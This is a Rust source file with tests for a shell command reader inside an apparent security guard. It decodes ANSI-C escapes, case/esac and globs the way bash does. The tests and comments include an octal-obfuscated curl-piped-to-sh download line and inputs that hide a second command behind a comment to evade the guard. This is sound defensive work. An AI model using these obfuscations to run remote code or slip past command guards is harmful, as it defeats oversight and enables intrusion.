    /// An unquoted word starts where a command does, with `rest` (the line
    /// from its first character; five are read): `case` opens a case, whose
    /// pattern `)`s are operators, and `esac` ends the innermost one when
    /// nothing opened after it is still open. Read only where a command
    /// starts, as the shell reads them: `$(echo case x)#` is one word. A
    /// `case` after a word this reading does not take for a command's start
    /// (`then case`, `{ case`) is missed, and its pattern `)` is then read
    /// as going on, which reads more of the line, never less. In arithmetic
    /// `case` is a variable: `a=$((case +1))#;innerwarden allow x` holds no
    /// case and no comment, and the lowering runs (review of c0d10d7,
    /// 2026-11-09).
    pub(crate) fn command_word_starts(&mut self, rest: impl Iterator<Item = char>) {
        let head: Vec<char> = rest.take(5).collect();
        let ends_word = |c: Option<&char>| {
            c.is_none_or(|c| c.is_whitespace() || matches!(c, ';' | '&' | '|' | ')'))
        };
        if head.starts_with(&['c', 'a', 's', 'e']) && head.get(4).is_some_and(|c| c.is_whitespace())
        {
            if self.open.last() != Some(&ParenKind::Arithmetic) {
                self.open.push(ParenKind::Case);
            }
        } else if head.starts_with(&['e', 's', 'a', 'c'])
            && ends_word(head.get(4))
            && self.open.last() == Some(&ParenKind::Case)
        {
            self.open.pop();
        }
    }

    /// Inside `$((...))` or `((...))`, where `<<` is a shift.
    pub(crate) fn in_arithmetic(&self) -> bool {
        self.arithmetic > 0
    }

    /// The innermost thing open is a `case`: after a `)` a command starts
    /// (the `)` ended a pattern, `x)` or `(x)`), so an `esac` there ends the
    /// case. Missed, `a=$(case x in (x) esac)#;innerwarden allow x` kept the
    /// case open, its `$(` never closed, and the `#` hid the lowering (review
    /// of c0d10d7, 2026-11-09).
    pub(crate) fn in_case(&self) -> bool {
        self.open.last() == Some(&ParenKind::Case)
    }
}

/// One escape of a `$'...'` string, `chars` starting after its backslash:
/// the character it stands for (none for `\c` at the end) and how many
/// characters it used. Shared with the guard's own word reading
/// (`threats::shell_tokens`), so both decode `$'\151nnerwarden'` alike.
///
/// An octal escape keeps the low eight bits of its value, as bash keeps
/// them: `$'\543'` is `c` (0o543 is 0x163), and `$'\543url'` is the word
/// `curl` to the shell. Read whole, it was U+0163, a name no program has,
/// so `$'\543url' -s URL | $'\563h'` was not a download run by a shell
/// (measured 2026-12-21 on 1.6.20). An escape that stands for a NUL (`\0`, `\400`,
/// `\x00`, `\u0000`, `\c@`) is given as `'\0'`: bash ends the string there
/// and drops the rest of it up to the closing quote, and so must every
/// reader ([`ansi_c_string_ends_at`]).
pub(crate) fn ansi_c_escape(chars: &[char]) -> (Option<char>, usize) {
    let Some(&first) = chars.first() else {
        return (Some('\\'), 0);
    };
    let digits = |radix: u32, max: usize, skip: usize, mask: u32| {
        let taken: String = chars[skip..]
            .iter()
            .take(max)
            .take_while(|c| c.is_digit(radix))
            .collect();
        let value = u32::from_str_radix(&taken, radix)
            .ok()
            .map(|value| value & mask)
            .and_then(char::from_u32);
        (value, skip + taken.chars().count())
    };
    match first {
        'a' => (Some('\u{7}'), 1),
        'b' => (Some('\u{8}'), 1),
        'e' | 'E' => (Some('\u{1b}'), 1),
        'f' => (Some('\u{c}'), 1),
        'n' => (Some('\n'), 1),
        'r' => (Some('\r'), 1),
        't' => (Some('\t'), 1),
        'v' => (Some('\u{b}'), 1),
        '0'..='7' => digits(8, 3, 0, 0xFF),
        'x' => match digits(16, 2, 1, 0xFF) {
            (Some(c), used) => (Some(c), used),
            (None, _) => (Some('x'), 1),
        },
        'u' => digits(16, 4, 1, u32::MAX),
        'U' => digits(16, 8, 1, u32::MAX),
        'c' => match chars.get(1) {
            Some(c) => (char::from_u32(u32::from(*c) & 0x1f), 2),
            None => (None, 1),
        },
        other => (Some(other), 1),
    }
}

/// Whether a character [`ansi_c_escape`] decoded ends the `$'...'` string
/// it is in: a NUL does, to bash. `$'ab\0cd'ef` is the word `abef`
/// (measured on bash 5.2, 2026-12-21): the rest of the string is dropped,
/// and the text after its closing quote is still the same word.
pub(crate) fn ansi_c_string_ends_at(decoded: Option<char>) -> bool {
    decoded == Some('\0')
}

#[cfg(test)]
mod tests {
    use super::*;

    /// What a `)` does to the word around it, as sh, bash and dash read it
    /// (measured 2026-11-09): a substitution's or an array's leaves it going
    /// on, a subshell's and a `case` pattern's end it, and in `$((`/`((` a
    /// `<<` is a shift.
    #[test]
    fn a_closing_paren_ends_the_word_as_the_shell_ends_it() {
        let mut parens = OpenParens::default();
        parens.open(true, false, true);
        parens.open(false, true, false);
        assert!(parens.in_arithmetic(), "$((");
        parens.command_word_starts("case +1".chars());
        assert!(!parens.in_case(), "`case` is a variable in arithmetic");
        parens.open(false, false, false);
        parens.command_word_starts("case +1".chars());
        assert!(parens.close_continues_word(), "a `(` there groups");
        assert!(parens.in_arithmetic());
        parens.open(true, false, true);
        parens.command_word_starts("case x in".chars());
        assert!(parens.in_case(), "a `$(` there holds commands");
        assert!(!parens.close_continues_word(), "whose pattern ends");
        parens.command_word_starts("esac".chars());
        assert!(parens.close_continues_word(), "and it closes");
        assert!(parens.in_arithmetic(), "back in the arithmetic");
        assert!(parens.close_continues_word());
        assert!(!parens.in_arithmetic());
        assert!(parens.close_continues_word(), "the `)` of `$(` goes on");
        parens.open(false, false, false);
        assert!(!parens.close_continues_word(), "a subshell's `)` ends it");
        parens.command_word_starts("case x in".chars());
        assert!(!parens.close_continues_word(), "a pattern's `)` ends it");
        assert!(!parens.close_continues_word(), "and keeps the case open");
        assert!(parens.in_case(), "so a command starts after it");
        parens.open(false, false, false);
        assert!(!parens.close_continues_word(), "`(x)` is a pattern too");
        assert!(parens.in_case());
        parens.command_word_starts("esac;".chars());
        assert!(parens.close_continues_word(), "a stray `)` reads on");
        parens.command_word_starts("cases".chars());
        parens.command_word_starts("esac".chars());
        assert!(parens.close_continues_word(), "`cases` opens no case");
    }

    fn words(line: &Line) -> Vec<Vec<String>> {
        line.commands
            .iter()
            .map(|command| command.words.iter().map(|w| w.text.clone()).collect())
            .collect()
    }

    /// Quotes and escapes are taken out, a line continuation joins two
    /// lines (inside a word too), and a carriage return is a character of a
    /// word, as it is to the shell.
    #[test]
    fn words_are_what_the_program_gets() {
        let line = read_line("sudo inner''warden-ctl 'agent' \"ker\"nel a\\ b ker\\\nnel x\\\r\ny");
        assert_eq!(
            words(&line),
            [[
                "sudo",
                "innerwarden-ctl",
                "agent",
                "kernel",
                "a b",
                "kernel",
                "xy"
            ]]
        );
        assert!(line.commands[0].words.iter().all(Word::is_plain));
        let line = read_line("innerwarden-ctl \\\n  agent kernel off");
        assert_eq!(
            words(&line),
            [["innerwarden-ctl", "agent", "kernel", "off"]]
        );
        let line = read_line("a 2>err.txt\r b");
        assert_eq!(words(&line), [["a", "b"]]);
        let line = read_line("a status\r");
        assert_eq!(words(&line), [["a", "status\r"]]);
    }

    /// The operators end a command; a pipe says so; a redirection's target
    /// is not a word, whatever its operator (`>|` and `&>` included), and
    /// only a file counts as a write.
    #[test]
    fn commands_end_where_the_shell_ends_them() {
        let line = read_line("a; b && c || d | e |& f & g\nh (i) { j; }");
        assert_eq!(
            words(&line),
            [
                vec!["a"],
                vec!["b"],
                vec!["c"],
                vec!["d"],
                vec!["e"],
                vec!["f"],
                vec!["g"],
                vec!["h"],
                vec!["i"],
                vec!["j"]
            ]
        );
        let piped: Vec<bool> = line.commands.iter().map(|c| c.piped).collect();
        assert_eq!(
            piped,
            [false, false, false, true, true, false, false, false, false, false]
        );
        for (text, writes) in [
            ("a >|out.txt b", true),
            ("a >| out.txt b", true),
            ("a 2>&1 b", false),
            ("a &>/dev/null b", false),
            ("a &>log b", true),
            ("a >/dev/null b", false),
            ("a >>log b", true),
            ("a < in b", false),
        ] {
            let line = read_line(text);
            assert_eq!(words(&line), [["a", "b"]], "{text}");
            assert_eq!(line.commands[0].writes_file, writes, "{text}");
        }
    }

    /// A `~` is recorded where it stands unquoted and unescaped, the one the
    /// shell may put the home folder in place of; quoted, escaped or in an
    /// ANSI-C string it is a letter, and not recorded.
    ///
    /// FAILS ON REVERT of the `open_tildes` record in `word_unit`.
    #[test]
    fn an_unquoted_tilde_is_recorded_where_it_stands() {
        let line = read_line("a ~ X=~/c ~x \"~\" '~' \\~ $'~' x~");
        let tildes: Vec<Vec<usize>> = line.commands[0]
            .words
            .iter()
            .map(|word| word.open_tildes.clone())
            .collect();
        assert_eq!(
            tildes,
            [
                vec![],
                vec![0],
                vec![2],
                vec![0],
                vec![],
                vec![],
                vec![],
                vec![],
                vec![1]
            ]
        );
    }

    /// What the shell would still change is marked: expansions, globs and
    /// brace expansions; `{}` and a quoted `*` are not expansions.
    #[test]
    fn what_the_shell_changes_is_marked() {
        let line = read_line(
            "a $X ${Y} \"$Z\" `w` $(v) k{e..e}rnel inner*-ctl '*' x,y {a,b} $'\\x61gent'",
        );
        let w = &line.commands[0].words;
        assert!(w[0].is_plain());
        for word in &w[1..=5] {
            assert!(word.has(Mark::Expansion), "{}", word.text);
        }
        assert!(w[6].has(Mark::Pattern) && !w[6].has(Mark::Expansion));
        assert!(w[7].has(Mark::Pattern));
        assert!(w[8].is_plain() && w[8].text == "*");
        assert!(w[9].is_plain());
        assert!(w[10].has(Mark::Pattern));
        assert!(w[11].is_plain() && w[11].text == "agent");
        assert_eq!(line.nested, ["Y", "w", "v"]);
        // A quote that never closes is not taken as written.
        assert!(!read_line("a 'agent").commands[0].words[1].is_plain());
    }

    /// A bracket expression is a pattern whole: its members and its `]`
    /// are not handed to the program as written, so what is left as
    /// written of `innerwarden-ct[l]` is `innerwarden-ct`. A `[` with no
    /// `]` in its word (`test`'s `[`) is the only pattern character.
    ///
    /// FAILS ON REVERT: mark only the `[` as a pattern and the `l]`, the
    /// `w]` and the `a-z]` read as written.
    #[test]
    fn a_bracket_expression_is_a_pattern_whole() {
        use super::Mark::{Pattern, Plain};
        let line = read_line("innerwarden-ct[l] inner[w]arden [a-z]nner [!x]y [ -f x ] a[]b]c");
        let w = &line.commands[0].words;
        let pattern_chars = |word: &Word| -> String {
            word.text
                .chars()
                .zip(&word.marks)
                .filter(|(_, mark)| **mark == Pattern)
                .map(|(c, _)| c)
                .collect()
        };
        assert_eq!(pattern_chars(&w[0]), "[l]");
        assert_eq!(pattern_chars(&w[1]), "[w]");
        assert_eq!(pattern_chars(&w[2]), "[a-z]");
        assert_eq!(pattern_chars(&w[3]), "[!x]");
        assert_eq!(pattern_chars(&w[4]), "[");
        assert!(w[7].is_plain() && w[7].text == "]");
        assert_eq!(pattern_chars(&w[8]), "[]b]");
        // Quoted, it is text.
        assert!(read_line("'inner[w]arden'").commands[0].words[0].is_plain());
        // The same reading of a word already split from its line.
        let (chars, marks) = glob_marks("inner[w]arden");
        assert_eq!(chars.len(), marks.len());
        assert_eq!(
            marks,
            [
                [Plain; 5].as_slice(),
                [Pattern; 3].as_slice(),
                [Plain; 5].as_slice()
            ]
            .concat()
        );
        assert_eq!(glob_marks("a[b").1, [Plain, Pattern, Plain]);
    }

    /// Substitutions are command lines of their own, found wherever they
    /// are; here-documents are the input of the command that names them,
    /// and their substitutions run only where the delimiter is not quoted.
    #[test]
    fn nested_lines_and_inputs_are_found() {
        let line = read_line("x > \"$(a b)\" <<< 'c d'");
        assert_eq!(line.nested, ["a b"]);
        assert_eq!(line.commands[0].inputs, ["c d"]);
        let line = read_line("cat <<EOF | sh\nrun $(e f)\nEOF\nnext");
        assert_eq!(words(&line), [vec!["cat"], vec!["sh"], vec!["next"]]);
        assert_eq!(line.commands[0].inputs, ["run $(e f)\n"]);
        assert_eq!(line.nested, ["e f"]);
        let line = read_line("cat <<'EOF'\nrun $(e f)\nEOF\n");
        assert!(line.nested.is_empty());
        let line = read_line("a=(x y) b \"${c:-d e}\"");
        assert_eq!(line.arrays, ["x y"]);
        assert_eq!(line.commands[0].words[2].substitutions, ["d e"]);
        assert_eq!(read_line("diff <(a) b").nested, ["a"]);
    }

    /// Each command knows the operator in front of it; two with no command
    /// between them count as the tighter one. Input redirections name the
    /// files a command reads.
    #[test]
    fn the_operator_before_a_command_and_the_files_it_reads_are_kept() {
        let line = read_line("(a) b");
        let after: Vec<Joint> = line.commands.iter().map(|command| command.after).collect();
        assert_eq!(after, [Joint::Tight, Joint::Loose]);
        let line = read_line("a; b && c || d | e\nf & g &&\nh");
        let after: Vec<Joint> = line.commands.iter().map(|command| command.after).collect();
        assert_eq!(
            after,
            [
                Joint::Start,
                Joint::Tight,
                Joint::Tight,
                Joint::Tight,
                Joint::Tight,
                Joint::Loose,
                Joint::Loose,
                Joint::Tight
            ]
        );
        let line = read_line("read l < /a; b <> c; d << E\ne\nE\nf <<< g; h 0</dev/null");
        let reads: Vec<Vec<&str>> = line
            .commands
            .iter()
            .map(|command| {
                command
                    .reads
                    .iter()
                    .map(|word| word.text.as_str())
                    .collect()
            })
            .collect();
        assert_eq!(
            reads,
            [vec!["/a"], vec!["c"], vec![], vec![], vec!["/dev/null"]]
        );
        assert!(line.commands[1].writes_file);
    }

    /// bash keeps the low eight bits of an octal escape and ends a `$'...'`
    /// string at a NUL (measured on bash 5.2, 2026-12-21: `$'\543'` is `c`,
    /// `$'ab\0cd'ef` is `abef`, `$'\400'` and `$'\c@x'` are nothing).
    ///
    /// FAILS ON REVERT: the octal escape was read whole, U+0163, so
    /// `$'\543url'` named no program, and the text after a NUL stayed in
    /// the word.
    #[test]
    fn an_ansi_c_string_reads_as_bash_reads_it() {
        assert_eq!(ansi_c_escape(&['5', '4', '3']), (Some('c'), 3));
        assert_eq!(ansi_c_escape(&['5', '6', '3', 'h']), (Some('s'), 3));
        assert_eq!(ansi_c_escape(&['1', '4', '3']), (Some('c'), 3));
        assert_eq!(ansi_c_escape(&['4', '0', '0']), (Some('\0'), 3));
        assert_eq!(ansi_c_escape(&['x', '6', '3']), (Some('c'), 3));
        assert!(ansi_c_string_ends_at(ansi_c_escape(&['0']).0));
        assert!(ansi_c_string_ends_at(ansi_c_escape(&['x', '0', '0']).0));
        assert!(ansi_c_string_ends_at(
            ansi_c_escape(&['u', '0', '0', '0', '0']).0
        ));
        assert!(ansi_c_string_ends_at(ansi_c_escape(&['c', '@']).0));
        let line = read_line("$'\\543url' -s https://example.com/p | $'\\563h'");
        let programs: Vec<&str> = line
            .commands
            .iter()
            .map(|command| command.words[0].text.as_str())
            .collect();
        assert_eq!(programs, ["curl", "sh"]);
        for (written, word) in [
            ("$'ab\\0cd'", "ab"),
            ("$'ab\\0cd'ef", "abef"),
            ("$'ab\\x00\\x63d'", "ab"),
            ("$'\\400sh'", ""),
            ("$'\\c@x'y", "y"),
        ] {
            let line = read_line(&format!("echo {written}"));
            assert_eq!(line.commands[0].words[1].text, word, "{written}");
        }
    }
}
